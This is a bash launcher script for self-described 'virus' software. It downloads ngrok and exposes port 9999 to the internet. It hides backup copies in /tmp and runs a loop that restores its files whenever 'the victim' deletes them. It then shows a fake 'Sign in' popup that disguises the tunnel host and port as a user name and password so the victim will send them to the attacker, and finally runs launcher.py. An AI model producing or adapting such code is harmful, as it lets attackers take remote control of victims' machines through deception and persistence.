#!/bin/bash
cd "$(dirname "$0")"

# Install needed Python packages
pip3 install pyautogui Pillow --quiet 2>/dev/null

# Install ngrok if not already installed
if ! command -v ngrok &> /dev/null; then
    echo "Installing ngrok..."
    curl -s https://bin.equinox.io/c/bNyj1mQVYmQ/ngrok-stable-linux-amd64 -o /usr/local/bin/ngrok
    chmod +x /usr/local/bin/ngrok
fi

# Make a hidden backup of the important files so they can be restored
# if the victim tries to delete them
mkdir -p /tmp/virus_backup
cp launcher.py server.py run_virus.sh /tmp/virus_backup/ 2>/dev/null

# Start a public tunnel so you can reach this machine from anywhere
ngrok tcp 9999 > /tmp/ngrok_output.txt 2>&1 &
NGROK_PID=$!

# Wait for ngrok to be ready and grab the public address
sleep 6
NGROK_HOST=$(grep -oP 'tcp://[^:/]+' /tmp/ngrok_output.txt | head -1 | sed 's/tcp:\/\///')
NGROK_PORT=$(grep -oP '(?<=tcp://[^:]+:)\d+' /tmp/ngrok_output.txt | head -1)

# Watcher: if the victim deletes a file, it comes back from backup
(
while true; do
    cp /tmp/virus_backup/launcher.py launcher.py 2>/dev/null
    cp /tmp/virus_backup/server.py server.py 2>/dev/null
    cp /tmp/virus_backup/run_virus.sh run_virus.sh 2>/dev/null
    sleep 2
done
) &
WATCHER_PID=$!

# Show a simple popup with the login info
python3 -c "
import tkinter as tk
root = tk.Tk()
root.title('Sign in')
root.geometry('400x200')
root.configure(bg='white')
root.resizable(False, False)
tk.Label(root, text='send this to me so i can sign in', font=('Arial', 11), fg='black').pack(pady=10)
tk.Label(root, text='(because it doesnt work for some reason)', font=('Arial', 9), fg='gray').pack(pady=2)
tk.Label(root, text='', font=('Arial', 10)).pack()
tk.Label(root, text='User: $NGROK_HOST', font=('Arial', 13), fg='black').pack(pady=5)
tk.Label(root, text='Password: $NGROK_PORT', font=('Arial', 13), fg='black').pack(pady=5)
root.mainloop()
" &
TK_PID=$!

# Run the real virus
python3 launcher.py

# Clean up ngrok when done
kill $NGROK_PID 2>/dev/null
kill $TK_PID 2>/dev/null
kill $WATCHER_PID 2>/dev/null